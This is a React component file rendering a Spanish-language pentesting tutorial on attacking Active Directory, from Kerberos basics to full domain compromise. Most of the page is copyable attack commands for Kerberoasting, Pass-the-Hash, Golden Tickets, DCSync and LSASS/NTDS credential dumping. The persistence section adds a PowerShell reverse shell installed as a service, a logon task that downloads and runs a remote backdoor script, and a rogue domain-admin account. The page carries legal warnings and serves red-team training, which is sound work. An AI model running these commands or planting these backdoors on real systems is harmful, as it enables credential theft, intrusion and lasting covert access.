// frontend/src/components/Hackademy/pages/ActiveDirectory.jsx
import React, { useState } from 'react';
import './pages.css';

const ActiveDirectory = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Explotación &gt; Active Directory Attacks
        </div>
        <h1 className="tutorial-title">Active Directory Attacks: Guía Completa de Explotación</h1>
        <p className="tutorial-subtitle">
          Aprende a enumerar, explotar y comprometer entornos Active Directory usando técnicas como 
          Kerberoasting, Pass-the-Hash, BloodHound, DCSync y más.
        </p>
        <div className="tutorial-meta">
          <span>🕒 45 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Active Directory, Windows, Kerberos, BloodHound, Pentesting</span>
        </div>
      </header>

      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA LEGAL:</strong> Este tutorial es solo con fines educativos. 
          Las técnicas descritas solo deben practicarse en entornos propios o con autorización 
          explícita. El uso no autorizado es ilegal.
        </div>

        {/* METÁFORA INICIAL */}
        <h2>🧠 Entendiendo Active Directory con una metáfora</h2>
        <p>
          Imagina un <strong>edificio de oficinas corporativo</strong> con cientos de empleados. 
          En la entrada hay un <strong>mostrador de seguridad</strong> con un guardia que controla 
          quién entra y qué permisos tiene cada persona.
        </p>
        <p>
          Ese guardia es el <strong>Controlador de Dominio (DC)</strong>. Cuando un empleado llega, 
          muestra su <strong>credencial (usuario/contraseña)</strong> y el guardia le da una 
          <strong>tarjeta de acceso temporal (TGT)</strong>. Con esa tarjeta, puede pedir acceso a 
          diferentes áreas del edificio (servidores, bases de datos) y el guardia le emite 
          <strong>pases específicos (Service Tickets)</strong> para cada área.
        </p>
        <p>
          Pero el sistema tiene vulnerabilidades:
        </p>
        <ul>
          <li><strong>Kerberoasting:</strong> Un empleado puede pedir un pase para el área de "IT" 
          aunque no trabaje allí, y si la contraseña del encargado de IT es débil, puede descifrarla</li>
          <li><strong>Pass-the-Hash:</strong> Si alguien roba la huella digital de un empleado, 
          puede usarla para hacerse pasar por él sin necesidad de la contraseña original</li>
          <li><strong>Golden Ticket:</strong> Si un atacante roba el libro maestro del guardia, 
          puede crear tarjetas para cualquier área sin restricciones</li>
          <li><strong>DCSync:</strong> Un atacante puede hacerse pasar por otro guardia y pedir 
          copias de todas las credenciales almacenadas</li>
        </ul>

        <div className="note-box">
          <strong>📌 Relación metáfora - realidad:</strong>
          <ul style={{ marginTop: '0.5rem' }}>
            <li><strong>Edificio corporativo</strong> → Red empresarial</li>
            <li><strong>Guardia de seguridad (mostrador)</strong> → Controlador de Dominio (DC)</li>
            <li><strong>Credencial de empleado</strong> → Usuario y contraseña</li>
            <li><strong>Tarjeta de acceso temporal</strong> → TGT (Ticket Granting Ticket)</li>
            <li><strong>Pases específicos por área</strong> → Service Tickets (TGS)</li>
            <li><strong>Áreas del edificio</strong> → Servicios (CIFS, HTTP, LDAP, etc.)</li>
            <li><strong>Robar huella digital</strong> → Pass-the-Hash</li>
            <li><strong>Robar libro maestro del guardia</strong> → Golden Ticket (hash de KRBTGT)</li>
            <li><strong>Hacerse pasar por otro guardia</strong> → DCSync</li>
          </ul>
        </div>

        <h2>1. Fundamentos de Active Directory</h2>

        <h3>Conceptos Clave</h3>
        <ul>
          <li><strong>Dominio:</strong> Unidad administrativa central que comparte base de datos de usuarios</li>
          <li><strong>Controlador de Dominio (DC):</strong> Servidor que autentica y autoriza usuarios</li>
          <li><strong>Forest:</strong> Conjunto de uno o más dominios que comparten esquema y catálogo global</li>
          <li><strong>OU (Organizational Unit):</strong> Contenedor para organizar usuarios/grupos</li>
          <li><strong>Kerberos:</strong> Protocolo de autenticación principal en AD</li>
          <li><strong>NTLM:</strong> Protocolo de autenticación heredado (fallback)</li>
        </ul>

        <h3>Protocolo Kerberos en Profundidad</h3>
        <div className="code-block">
          <div className="code-header">
            <span>Explicación del flujo Kerberos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('1. AS-REQ → 2. AS-REP (TGT) → 3. TGS-REQ → 4. TGS-REP (Service Ticket) → 5. AP-REQ', 'code0')}
            >
              {copied === 'code0' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`FLUJO KERBEROS DETALLADO:

PASO 1: AS-REQ (Authentication Service Request)
- Cliente envía timestamp cifrado con hash de su password
- Incluye: nombre de usuario, ID del servicio TGS

PASO 2: AS-REP (Authentication Service Reply)
- KDC (DC) verifica credenciales
- Responde con TGT (Ticket Granting Ticket)
- TGT cifrado con clave secreta del KDC (KRBTGT)

PASO 3: TGS-REQ (Ticket Granting Service Request)
- Cliente envía TGT + autenticador + SPN del servicio destino
- Prueba que posee el TGT válido

PASO 4: TGS-REP (Ticket Granting Service Reply)
- KDC verifica TGT y permisos
- Genera Service Ticket cifrado con clave del servicio destino
- Incluye copia de la clave de sesión

PASO 5: AP-REQ (Application Request)
- Cliente envía Service Ticket al servicio destino
- Servicio descifra con su propia clave
- Establece sesión autenticada

VULNERABILIDADES DE CADA PASO:
- Paso 2: Kerberoasting (solicitar TGS para servicio)
- Paso 3: Pass-the-Ticket (reutilizar tickets robados)
- Paso 4: Delegación no restringida (abuso de forwarding)
- Paso 5: SMB Relay (capturar y reenviar hashes NTLM)`}
          </code></pre>
        </div>

        <h2>2. Fase de Reconocimiento y Enumeración</h2>

        <h3>2.1 Enumeración sin credenciales</h3>

        <div className="code-block">
          <div className="code-header">
            <span>Enumeración inicial sin credenciales</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('nmap -p 88,389,445,636,3268-3269 <IP>', 'code1')}
            >
              {copied === 'code1' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# ESCANEO DE PUERTOS AD
nmap -p 53,88,135,139,389,445,464,593,636,3268-3269,3389 <target> -sV -sC

# ENUMERACIÓN DE DOMINIO CON KERBEROS
nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='DOMINIO.LOCAL' <target>

# RECOLECCIÓN DE INFORMACIÓN CON LDAP ANÓNIMO
ldapsearch -x -H ldap://<target> -b "dc=dominio,dc=local"
ldapsearch -x -H ldap://<target> -b "dc=dominio,dc=local" "(objectClass=user)" sAMAccountName

# ENUMERACIÓN DE COMPARTIDOS SMB
smbclient -L //<target>/ -N
crackmapexec smb <target> --shares -u '' -p ''

# DETECCIÓN DE DC
nslookup -type=SRV _ldap._tcp.dc._msdcs.dominio.local`}
          </code></pre>
        </div>

        <h3>2.2 Enumeración con credenciales válidas</h3>

        <div className="code-block">
          <div className="code-header">
            <span>Herramientas de enumeración con credenciales</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('bloodhound-python -d dominio.local -u usuario -p password -ns <DC> -c all', 'code2')}
            >
              {copied === 'code2' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# BLOODHOUND (RECOLECCIÓN)
bloodhound-python -d dominio.local -u usuario -p password -ns <IP_DC> -c all

# POWERSHELL (DESDE MÁQUINA WINDOWS)
Import-Module ActiveDirectory
Get-ADUser -Filter * -Properties *
Get-ADGroup -Filter * | % { Get-ADGroupMember $_ }

# CRACKMAPEXEC
crackmapexec smb <target> -u usuario -p password --users
crackmapexec smb <target> -u usuario -p password --groups
crackmapexec smb <target> -u usuario -p password --loggedon-users
crackmapexec smb <target> -u usuario -p password --sessions
crackmapexec smb <target> -u usuario -p password --disks
crackmapexec smb <target> -u usuario -p password --pass-pol

# ENUM4LINUX
enum4linux -a -u usuario -p password <target>

# LDAPDOMAINDUMP
ldapdomaindump ldap://<target> -u 'DOMINIO\\usuario' -p password

# POWERVIEW (PowerShell)
. .\\PowerView.ps1
Get-NetUser | select samaccountname,description
Get-NetGroup -GroupName "Domain Admins"
Get-NetComputer -OperatingSystem "Windows Server*"
Find-LocalAdminAccess
Get-NetSession -ComputerName <computername>`}
          </code></pre>
        </div>

        <h2>3. Técnicas de Movimiento Lateral y Escalada</h2>

        <h3>3.1 Kerberoasting</h3>

        <div className="warning-box">
          <strong>⚠️ KERBEROASTING:</strong>
          <p>Solicitar tickets de servicio (TGS) para cuentas con SPN (Service Principal Name). 
          Estos tickets están cifrados con la clave de la cuenta de servicio. Si la contraseña 
          es débil, podemos crackearla offline.</p>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Kerberoasting - Extracción y cracking</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('GetUserSPNs.py dominio.local/usuario:password -dc-ip <DC> -request', 'code3')}
            >
              {copied === 'code3' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# KERBEROASTING CON IMPACKET (LINUX)
GetUserSPNs.py dominio.local/usuario:password -dc-ip <IP_DC> -request -outputfile kerberoast.txt

# KERBEROASTING CON POWERSHELL (WINDOWS)
Add-Type -AssemblyName System.IdentityModel
New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList "MSSQLSvc/servidor.dominio.local"

# Extraer tickets (después de solicitarlos)
klist

# Exportar tickets con Mimikatz
mimikatz # kerberos::list /export

# CRACKING CON HASHCAT
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt

# CRACKING CON JOHN
john --format=krb5tgs kerberoast.txt --wordlist=/usr/share/wordlists/rockyou.txt

# EJEMPLO DE TICKET TGS CIFRADO:
$krb5tgs$23$*servicio_dominio$DOMINIO.LOCAL$servicio/servidor.dominio.local*$<hash>...`}
          </code></pre>
        </div>

        <h3>3.2 AS-REP Roasting</h3>

        <div className="note-box">
          <strong>🎯 AS-REP ROASTING:</strong>
          <p>Si una cuenta tiene deshabilitada la preautenticación Kerberos (UF_DONT_REQUIRE_PREAUTH), 
          podemos solicitar un AS-REP que contiene datos cifrados con la clave del usuario. 
          Estos hashes también se pueden crackear offline.</p>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>AS-REP Roasting</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('GetNPUsers.py dominio.local/ -usersfile usuarios.txt -dc-ip <IP> -format hashcat', 'code4')}
            >
              {copied === 'code4' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# DETECTAR USUARIOS SIN PREAUTH (PowerView)
Get-DomainUser -PreauthNotRequired -Properties samaccountname

# AS-REP Roasting con Impacket
GetNPUsers.py dominio.local/ -usersfile usuarios.txt -dc-ip <IP_DC> -format hashcat

# EJEMPLO DESDE WINDOWS (con Rubeus)
Rubeus.exe asreproast /format:hashcat /outfile:hashes.txt

# FORMATO DE HASH
$krb5asrep$23$usuario@DOMINIO.LOCAL:<hash>

# CRACKING CON HASHCAT
hashcat -m 18200 asrep_hashes.txt /usr/share/wordlists/rockyou.txt`}
          </code></pre>
        </div>

        <h3>3.3 Pass-the-Hash (PtH)</h3>

        <div className="code-block">
          <div className="code-header">
            <span>Ataques Pass-the-Hash</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('psexec.py dominio.local/usuario@<target> -hashes LMHASH:NTHASH', 'code5')}
            >
              {copied === 'code5' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# OBTENER HASHES (Mimikatz)
mimikatz # sekurlsa::logonpasswords
mimikatz # lsadump::sam

# PASS-THE-HASH CON IMPACKET (LINUX)
psexec.py dominio.local/usuario@<target> -hashes LMHASH:NTHASH
wmiexec.py dominio.local/usuario@<target> -hashes :NTHASH
smbexec.py dominio.local/usuario@<target> -hashes :NTHASH

# PASS-THE-HASH CON CRACKMAPEXEC
crackmapexec smb <target> -u usuario -H NTHASH -x whoami

# PASS-THE-HASH CON POWERSHELL (Invitado-WMIC)
$secpass = ConvertTo-SecureString "hash" -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential("usuario", $secpass)
Invoke-Command -ComputerName <target> -Credential $cred -ScriptBlock { whoami }

# MIMIKATZ PTH
mimikatz # sekurlsa::pth /user:usuario /domain:dominio.local /ntlm:NTHASH /run:powershell.exe

# EJEMPLO PRÁCTICO
# Extraer hashes de memoria (LSASS)
procdump64.exe -accepteula -ma lsass.exe lsass.dmp
# En Linux, extraer hashes con pypykatz
pypykatz lsa minidump lsass.dmp`}
          </code></pre>
        </div>

        <h3>3.4 Pass-the-Ticket (Silver/Golden Tickets)</h3>

        <div className="code-block">
          <div className="code-header">
            <span>Creación de Golden y Silver Tickets</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('mimikatz # kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-... /krbtgt:KRBTGT_HASH /id:500 /ptt', 'code6')}
            >
              {copied === 'code6' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. OBTENER HASH DE KRBTGT (DESDE DC)
mimikatz # lsadump::dcsync /user:dominio\\krbtgt
# O desde NTDS.dit
secretsdump.py -ntds ntds.dit -system system.hive LOCAL

# 2. OBTENER SID DEL DOMINIO
whoami /user
o con PowerView: Get-DomainSID

# 3. CREAR GOLDEN TICKET (ACCESO TOTAL)
mimikatz # kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-... /krbtgt:KRBTGT_HASH /id:500 /ptt

# 4. VERIFICAR TICKET
klist

# 5. ACCEDER A RECURSOS
dir \\\\DC\\C$

# SILVER TICKET (SERVICIO ESPECÍFICO)
# Obtener hash de cuenta de servicio (ej: CIFS para SMB)
mimikatz # lsadump::lsa /inject /name:svc_sql

# Crear Silver Ticket para servicio CIFS
mimikatz # kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-... /target:DC.dominio.local /service:cifs /rc4:SERVICIO_HASH /id:500 /ptt

# Verificar acceso SMB
dir \\\\DC\\C$

# CON IMPACKET (ticketer.py)
ticketer.py -nthash KRBTGT_HASH -domain-sid S-1-5-21-... -domain dominio.local Administrator
export KRB5CCNAME=Administrator.ccache
psexec.py -k -no-pass dominio.local/Administrator@DC.dominio.local`}
          </code></pre>
        </div>

        <h3>3.5 DCSync Attack</h3>

        <div className="warning-box">
          <strong>⚠️ DCSYNC:</strong>
          <p>Simula el comportamiento de un DC para solicitar replicación de contraseñas. 
          Requiere permisos de replicación (generalmente Admin Domain, Enterprise Admins).</p>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>DCSync con Mimikatz e Impacket</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('secretsdump.py -just-dc dominio.local/usuario:password@<DC>', 'code7')}
            >
              {copied === 'code7' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# DCSYNC CON MIMIKATZ (DESDE WINDOWS)
# Requiere privilegios DA o permisos de replicación
mimikatz # lsadump::dcsync /user:administrator
mimikatz # lsadump::dcsync /user:krbtgt
mimikatz # lsadump::dcsync /user:usuario /domain:dominio.local

# DCSYNC CON IMPACKET (LINUX)
secretsdump.py -just-dc dominio.local/usuario:password@<IP_DC>
secretsdump.py -just-dc-user krbtgt dominio.local/usuario:password@<IP_DC>
secretsdump.py -just-dc-ntlm dominio.local/usuario:password@<IP_DC>

# DCSYNC CON CRACKMAPEXEC
crackmapexec smb <DC> -u usuario -p password --ntds

# OBTENER TODOS LOS HASHES DEL DOMINIO
secretsdump.py dominio.local/usuario:password@<DC> -outputfile dominio_hashes

# EJEMPLO DE SALIDA:
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NTLM_HASH>:::
# krbtgt:502:aad3b435b51404eeaad3b435b51404ee:<KRBTGT_HASH>:::`}
          </code></pre>
        </div>

        <h2>4. BloodHound - Análisis de Rutas de Ataque</h2>

        <h3>4.1 Recolección y Análisis</h3>

        <div className="code-block">
          <div className="code-header">
            <span>BloodHound - Recolección y consultas</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('SharpHound.exe -c All --zipfilename data', 'code8')}
            >
              {copied === 'code8' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# RECOLECCIÓN CON SHARPHOUND (WINDOWS)
SharpHound.exe -c All --zipfilename data

# RECOLECCIÓN CON BLOODHOUND-PYTHON (LINUX)
bloodhound-python -d dominio.local -u usuario -p password -gc DC.dominio.local -c all

# INICIAR BLOODHOUND (NEO4J + BLOODHOUND)
sudo neo4j start
# Abrir navegador: http://localhost:7474 (credenciales por defecto: neo4j/neo4j)
# Luego ejecutar BloodHound

# CONSULTAS ÚTILES EN BLOODHOUND:
# 1. Encontrar todos los administradores del dominio
MATCH p = (g:Group)-[:Contains*1..]->(m:User) WHERE g.name = 'DOMAIN ADMINS@DOMINIO.LOCAL' RETURN m

# 2. Encontrar rutas de escalación a Domain Admins
MATCH p = (u:User)-[:MemberOf|AdminTo|HasSession|CanRDP|ExecuteDCOM|AllowedToDelegate|HasSPN*1..]->(g:Group) WHERE g.name = 'DOMAIN ADMINS@DOMINIO.LOCAL' RETURN p

# 3. Encontrar usuarios con sesiones en máquinas
MATCH (u:User)-[:HasSession]->(c:Computer) RETURN u.name, c.name

# 4. Encontrar relaciones Kerberoastable
MATCH (u:User {hasspn:true}) RETURN u.name, u.hasspn`}
          </code></pre>
        </div>

        <h2>5. Post-Explotación y Persistencia</h2>

        <h3>5.1 Dumping de Credenciales</h3>

        <div className="code-block">
          <div className="code-header">
            <span>Extracción de credenciales adicionales</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('secretsdump.py -just-dc-ntlm dominio.local/usuario:password@<DC>', 'code9')}
            >
              {copied === 'code9' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# DUMP DE LSASS EN MEMORIA (WINDOWS)
tasklist | findstr lsass
procdump64.exe -accepteula -ma lsass.exe lsass.dmp

# EXTRAER HASHES DEL DUMP (LINUX)
pypykatz lsa minidump lsass.dmp

# DUMP DE SAM (HASHES LOCALES)
reg save hklm\\sam sam.save
reg save hklm\\system system.save
secretsdump.py -sam sam.save -system system.save LOCAL

# DUMP DE NTDS.DIT (TODOS LOS HASHES DEL DOMINIO)
# Método 1: Con ntdsutil (en DC)
ntdsutil "ac i ntds" "ifm" "create full C:\\temp" q q

# Método 2: Con secretsdump.py (remoto)
secretsdump.py dominio.local/Administrator:password@<DC> -just-dc-ntlm

# DUMP DE CREDENCIALES DE NAVEGADORES
# Lazagne (Windows)
lazagne.exe all

# Mimikatz - Extraer credenciales de sesiones activas
mimikatz # sekurlsa::logonpasswords
mimikatz # lsadump::lsa /patch`}
          </code></pre>
        </div>

        <h3>5.2 Técnicas de Persistencia</h3>

        <div className="code-block">
          <div className="code-header">
            <span>Mantener acceso en el dominio</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('net group "Domain Admins" hacker /add /domain', 'code10')}
            >
              {copied === 'code10' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. CREAR NUEVO USUARIO ADMINISTRADOR
net user hacker Password123! /add /domain
net group "Domain Admins" hacker /add /domain

# 2. CREAR TICKET DORADO (GOLDEN TICKET) - YA VISTO
mimikatz # kerberos::golden /user:Administrator /domain:dominio.local /sid:S-1-5-21-... /krbtgt:KRBTGT_HASH /id:500 /ptt

# 3. INSTALAR SERVICIO PERSISTENTE (WINDOWS)
sc create HackService binPath= "cmd /c start powershell.exe -NoP -Sta -NonI -W Hidden -c \"$c=New-Object System.Net.Sockets.TCPClient('10.10.10.10',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb + 'PS ' + (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length)}}\""
sc start HackService

# 4. SCHEDULED TASK (TAREA PROGRAMADA)
schtasks /create /tn "HackBackdoor" /tr "powershell -c IEX(New-Object Net.WebClient).DownloadString('http://10.10.10.10/backdoor.ps1')" /sc onlogon /ru SYSTEM

# 5. DC BACKDOOR - ACL PERSISTENCE
# Dar permisos DCSync a un usuario
Add-ObjectAcl -TargetDistinguishedName "dc=dominio,dc=local" -PrincipalSamAccountName hacker -Rights DCSync`}
          </code></pre>
        </div>

        <h2>6. Escenario Práctico Completo</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Escenario de ataque AD completo</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy('# 1. Recon → 2. Kerberoasting → 3. Cracking → 4. BloodHound → 5. DCSync', 'code11')}
            >
              {copied === 'code11' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# ESCENARIO COMPLETO DE COMPROMISO AD

# FASE 1: RECONOCIMIENTO INICIAL
nmap -p 53,88,135,139,389,445,464,593,636,3268-3269,3389 10.10.10.10 -sV -sC
crackmapexec smb 10.10.10.10 -u '' -p '' --shares
ldapsearch -x -H ldap://10.10.10.10 -b "dc=empresa,dc=local" | grep -i "user"

# FASE 2: ENUMERACIÓN CON CREDENCIALES (obtenidas por phishing/fuerza bruta)
crackmapexec smb 10.10.10.10 -u usuario -p Password123 --users
bloodhound-python -d empresa.local -u usuario -p Password123 -ns 10.10.10.10 -c all

# FASE 3: KERBEROASTING
GetUserSPNs.py empresa.local/usuario:Password123 -dc-ip 10.10.10.10 -request -outputfile kerberoast.txt

# FASE 4: CRACKING
hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt --force

# FASE 5: ACCESO CON CREDENCIALES DE SERVICIO
crackmapexec smb 10.10.10.10 -u svc_sql -p PasswordCracked --local-auth
psexec.py empresa.local/svc_sql:PasswordCracked@10.10.10.10

# FASE 6: ESCALADA DE PRIVILEGIOS EN MÁQUINA COMPROMETIDA
whoami /priv
# Si tiene SeImpersonatePrivilege → JuicyPotato/RoguePotato

# FASE 7: DUMP DE HASHES DESDE MÁQUINA COMPROMETIDA
mimikatz # sekurlsa::logonpasswords
mimikatz # lsadump::sam

# FASE 8: MOVIMIENTO LATERAL CON PASS-THE-HASH
crackmapexec smb 10.10.10.0/24 -u Administrador -H NTHASH --local-auth
psexec.py empresa.local/Administrador@10.10.10.20 -hashes :NTHASH

# FASE 9: DCSYNC PARA OBTENER TODOS LOS HASHES
secretsdump.py -just-dc empresa.local/Administrador:password@10.10.10.10

# FASE 10: PERSISTENCIA (GOLDEN TICKET)
mimikatz # lsadump::dcsync /user:krbtgt
mimikatz # kerberos::golden /user:Administrador /domain:empresa.local /sid:S-1-5-21-... /krbtgt:KRBTGT_HASH /id:500 /ptt

# FASE 11: ACCESO TOTAL AL DOMINIO
dir \\\\DC\\C$
psexec.py empresa.local/Administrador@DC.empresa.local -k -no-pass`}
          </code></pre>
        </div>

        <h2>7. Herramientas Esenciales para AD</h2>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Herramienta</th>
                <th>Función</th>
                <th>Instalación</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>Impacket</strong></td>
                <td>Suite de herramientas Python (psexec, secretsdump, GetUserSPNs)</td>
                <td>pip3 install impacket</td>
              </tr>
              <tr>
                <td><strong>BloodHound</strong></td>
                <td>Análisis visual de relaciones AD</td>
                <td>sudo apt install bloodhound</td>
              </tr>
              <tr>
                <td><strong>CrackMapExec</strong></td>
                <td>Post-explotación y enumeración</td>
                <td>pip3 install crackmapexec</td>
              </tr>
              <tr>
                <td><strong>Mimikatz</strong></td>
                <td>Extracción de credenciales y tickets</td>
                <td>Descarga desde GitHub</td>
              </tr>
              <tr>
                <td><strong>PowerView</strong></td>
                <td>Enumeración PowerShell</td>
                <td>Parte de PowerSploit</td>
              </tr>
              <tr>
                <td><strong>Rubeus</strong></td>
                <td>Ataques Kerberos</td>
                <td>Compilar desde GitHub</td>
              </tr>
              <tr>
                <td><strong>Kerbrute</strong></td>
                <td>Enumeración de usuarios Kerberos</td>
                <td>Descarga binario</td>
              </tr>
            </tbody>
          </table>
        </div>

        <div className="note-box">
          <strong>📚 LABORATORIOS PARA PRACTICAR:</strong>
          <ul>
            <li><strong>HackTheBox - Active Directory Machines:</strong> Forest, Sauna, Cascade, Blackfield</li>
            <li><strong>TryHackMe - AD Rooms:</strong> Active Directory Basics, Attacktive Directory, Breaching AD</li>
            <li><strong>Pentester Academy - Active Directory</strong></li>
            <li><strong>VulnHub - Active Directory CTF:</strong> HEIST, BBS</li>
          </ul>
        </div>

        <div className="warning-box">
          <strong>⚠️ PRECAUCIONES LEGALES:</strong>
          <ul>
            <li>Nunca ataques entornos AD sin autorización explícita</li>
            <li>Estas técnicas solo deben usarse en laboratorios propios o pentesting autorizado</li>
            <li>Los ataques DCSync y Golden Tickets pueden causar inestabilidad en el dominio</li>
            <li>Siempre documenta y obtén permiso por escrito antes de probar en entornos reales</li>
          </ul>
        </div>

        <div className="tip-box">
          <strong>🚀 CONSEJOS PARA CERTIFICACIONES:</strong>
          <ul>
            <li><strong>OSCP:</strong> Practica AD básico (enumeración, Kerberoasting simple)</li>
            <li><strong>CRTP (Certified Red Team Professional):</strong> Enfocado 100% en AD</li>
            <li><strong>OSEP:</strong> AD avanzado, evasión de AV, bypass de restricciones</li>
            <li><strong>PNPT:</strong> Incluye AD en el examen práctico</li>
          </ul>
        </div>

        <div className="note-box">
          <strong>📖 GLOSARIO RÁPIDO DE ATAQUES:</strong>
          <ul>
            <li><strong>Kerberoasting:</strong> Solicitar tickets de servicio para crackear contraseñas offline</li>
            <li><strong>AS-REP Roasting:</strong> Ataque a usuarios sin preautenticación Kerberos</li>
            <li><strong>Pass-the-Hash:</strong> Usar hash NTLM para autenticarse sin contraseña</li>
            <li><strong>Pass-the-Ticket:</strong> Reutilizar tickets Kerberos robados</li>
            <li><strong>Golden Ticket:</strong> Ticket maestro con acceso a todo el dominio (hash KRBTGT)</li>
            <li><strong>Silver Ticket:</strong> Ticket para un servicio específico</li>
            <li><strong>DCSync:</strong> Simular DC para obtener todos los hashes del dominio</li>
            <li><strong>SMB Relay:</strong> Capturar y reenviar autenticaciones NTLM</li>
          </ul>
        </div>

      </main>

      <footer className="tutorial-navigation">
        <a href="/hackademy/ctf-strategies" className="nav-button prev">
          ← CTF Strategies & Methodologies
        </a>
        <a href="/hackademy/jwt-attacks" className="nav-button next">
          JWT Attacks & Token Manipulation →
        </a>
      </footer>
    </div>
  );
};

export default ActiveDirectory;